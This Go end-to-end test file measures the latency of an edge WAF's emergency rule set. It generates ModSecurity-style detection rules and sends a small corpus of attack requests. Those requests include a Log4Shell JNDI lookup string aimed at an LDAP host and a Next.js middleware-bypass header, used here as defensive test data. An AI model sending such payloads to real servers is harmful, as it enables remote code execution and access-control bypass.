//go:build !no_pg

package e2e_test

import (
	"encoding/json"
	"fmt"
	"math"
	"os"
	"testing"
	"time"

	"github.com/google/uuid"
	"github.com/jackc/pgx/v5/pgxpool"

	"github.com/onebox-faas/faas/pkg/api"
	"github.com/onebox-faas/faas/pkg/state"
)

// The WAF emergency latency gate (ADR-20261202210153 decision 5, amendment
// 1): with the full rule set, the check's p95 is at most 0.5 ms up to 250
// req/s and 1 ms up to 500 req/s, and at most 0.5% of checks are skipped.
const (
	wafEmergencyGateP95Seconds     = 0.0005
	wafEmergencyGateHighRate       = 250
	wafEmergencyGateHighP95Seconds = 0.001
	wafEmergencyGateMaxSkipped     = 0.005
)

// wafEmergencyGateP95 is the p95 the gate allows at rate.
func wafEmergencyGateP95(rate int) float64 {
	if rate > wafEmergencyGateHighRate {
		return wafEmergencyGateHighP95Seconds
	}
	return wafEmergencyGateP95Seconds
}

// wafEmergencyLoadRules is n rules in observe: the starter library first,
// then generated rules in the shapes emergency rules take (a regular
// expression over the URI, headers and arguments, a phrase list over headers
// and cookies, an argument-name match, and a chain gated on the path), none
// of which the load corpus's benign requests match.
func wafEmergencyLoadRules(t *testing.T, n int) api.EdgeWAFEmergencyRuleSet {
	t.Helper()
	if n > api.EdgeWAFEmergencyRulesMax {
		t.Fatalf("FAAS_E2E_WAF_LOAD_EMERGENCY=%d: at most %d rules", n, api.EdgeWAFEmergencyRulesMax)
	}
	raw, err := os.ReadFile("../../pkg/edgewaf/emergency_library.json")
	if err != nil {
		t.Fatal(err)
	}
	var set api.EdgeWAFEmergencyRuleSet
	if err := json.Unmarshal(raw, &set); err != nil {
		t.Fatalf("library: %v", err)
	}
	if len(set.Rules) > n {
		set.Rules = set.Rules[:n]
	}
	for num := len(set.Rules) + 1; len(set.Rules) < n; num++ {
		id := 10000 + num
		var rule string
		switch num % 4 {
		case 0:
			rule = fmt.Sprintf(`SecRule REQUEST_URI|REQUEST_HEADERS|ARGS "@rx (?:gm%04d|cve-2026-%04d)[^a-z]{0,8}(?:exec|eval)\(" "id:%d,phase:2,t:none,t:urlDecodeUni,t:lowercase,msg:'load rule'"`, num, num, id)
		case 1:
			rule = fmt.Sprintf(`SecRule REQUEST_HEADERS|REQUEST_COOKIES "@pm probe%04da probe%04db probe%04dc" "id:%d,phase:1,t:none,t:lowercase,msg:'load rule'"`, num, num, num, id)
		case 2:
			rule = fmt.Sprintf(`SecRule ARGS_NAMES|ARGS "@rx ^(?:__gm%04d|x-gm%04d)" "id:%d,phase:2,t:none,t:urlDecodeUni,msg:'load rule'"`, num, num, id)
		default:
			rule = fmt.Sprintf("SecRule REQUEST_URI \"@beginsWith /gm%04d/\" \"id:%d,phase:1,chain,msg:'load rule'\"\n  SecRule REQUEST_HEADERS:user-agent \"@contains gm-scanner\" \"t:lowercase\"", num, id)
		}
		set.Rules = append(set.Rules, api.EdgeWAFEmergencyRule{
			ID: fmt.Sprintf("GM-%04d", num), Title: fmt.Sprintf("load rule %d", num), Reference: "CVE-2026-0001",
			Mode: api.EdgeWAFEmergencyModeObserve, Rule: rule,
		})
	}
	for i := range set.Rules {
		set.Rules[i].Mode = api.EdgeWAFEmergencyModeObserve
	}
	if p := set.Validate(); p != nil {
		t.Fatalf("emergency load rules: %s", p.Detail)
	}
	return set
}

// wafEmergencyLoadAttacks are requests the starter library's rules match.
func wafEmergencyLoadAttacks() []wafLoadRequest {
	return []wafLoadRequest{
		{path: "/", header: map[string]string{"User-Agent": "${jndi:ldap://203.0.113.9:1389/a}"}, attack: true},
		{path: "/admin", header: map[string]string{"User-Agent": "Mozilla/5.0", "X-Middleware-Subrequest": "middleware:middleware:middleware"}, attack: true},
	}
}

// writeWAFEmergencyLoadRules stores set as edge_waf_emergency_rules and
// waits until gatewayd-internal reports it applied.
func writeWAFEmergencyLoadRules(t *testing.T, pool *pgxpool.Pool, set api.EdgeWAFEmergencyRuleSet) {
	t.Helper()
	store := state.NewPgStore(pool)
	value, err := json.Marshal(set)
	if err != nil {
		t.Fatal(err)
	}
	row, err := store.UpsertRuntimeConfig(t.Context(), state.RuntimeConfigUpdate{Key: api.EdgeWAFEmergencyRulesKey, Scope: state.RuntimeConfigScopeGlobal,
		DesiredValue: value, ApplyMode: state.RuntimeConfigApplyHot, ActorID: uuid.NewString(), Reason: "waf emergency load e2e"})
	if err != nil {
		t.Fatalf("write emergency rules: %v", err)
	}
	deadline := time.Now().Add(30 * time.Second)
	for {
		receipts, err := store.ListRuntimeConfigApplyReceipts(t.Context(), []string{api.EdgeWAFEmergencyRulesKey})
		for _, r := range receipts {
			if err == nil && r.Daemon == "gatewayd-internal" && r.Version >= row.Version {
				if r.Status != state.RuntimeConfigReceiptApplied {
					t.Fatalf("gatewayd-internal did not apply %d emergency rules: %s %s", len(set.Rules), r.Status, r.Error)
				}
				return
			}
		}
		if time.Now().After(deadline) {
			t.Fatalf("emergency rules v%d not applied by gatewayd-internal within 30s (err %v)", row.Version, err)
		}
		time.Sleep(100 * time.Millisecond)
	}
}

func reportWAFEmergencyLoad(t *testing.T, rate int, checks wafInlineScrape, gate bool) {
	t.Helper()
	ran := checks.emergencyBuckets[math.Inf(1)]
	skipped := checks.emergencyOutcomes["skipped"]
	skippedFraction := skipped / math.Max(ran+skipped, 1)
	p95 := bucketQuantile(checks.emergencyBuckets, 0.95)
	t.Logf("rate %5d req/s: emergency check p50 %.3f ms, p95 %.3f ms, p99 %.3f ms; %.0f checks, skipped %.2f%%, errors %.0f, matches %.0f",
		rate, 1000*bucketQuantile(checks.emergencyBuckets, 0.50), 1000*p95, 1000*bucketQuantile(checks.emergencyBuckets, 0.99),
		ran, 100*skippedFraction, checks.emergencyOutcomes["error"], checks.emergencyMatches)
	if checks.emergencyOutcomes["error"] > 0 {
		t.Errorf("rate %d: %.0f emergency checks errored", rate, checks.emergencyOutcomes["error"])
	}
	if checks.emergencyMatches == 0 {
		t.Errorf("rate %d: no emergency rule matched the corpus's emergency attacks", rate)
	}
	if !gate || rate > wafGateMaxRate {
		return
	}
	switch {
	case ran < wafGateMinChecksRun:
		t.Errorf("emergency gate: rate %d ran %.0f checks, too few to judge (want at least %d)", rate, ran, wafGateMinChecksRun)
	case p95 > wafEmergencyGateP95(rate):
		t.Errorf("emergency gate: rate %d check p95 %.3f ms exceeds %.1f ms", rate, 1000*p95, 1000*wafEmergencyGateP95(rate))
	case skippedFraction > wafEmergencyGateMaxSkipped:
		t.Errorf("emergency gate: rate %d skipped %.2f%% of emergency checks, over %.1f%%", rate, 100*skippedFraction, 100*wafEmergencyGateMaxSkipped)
	}
}
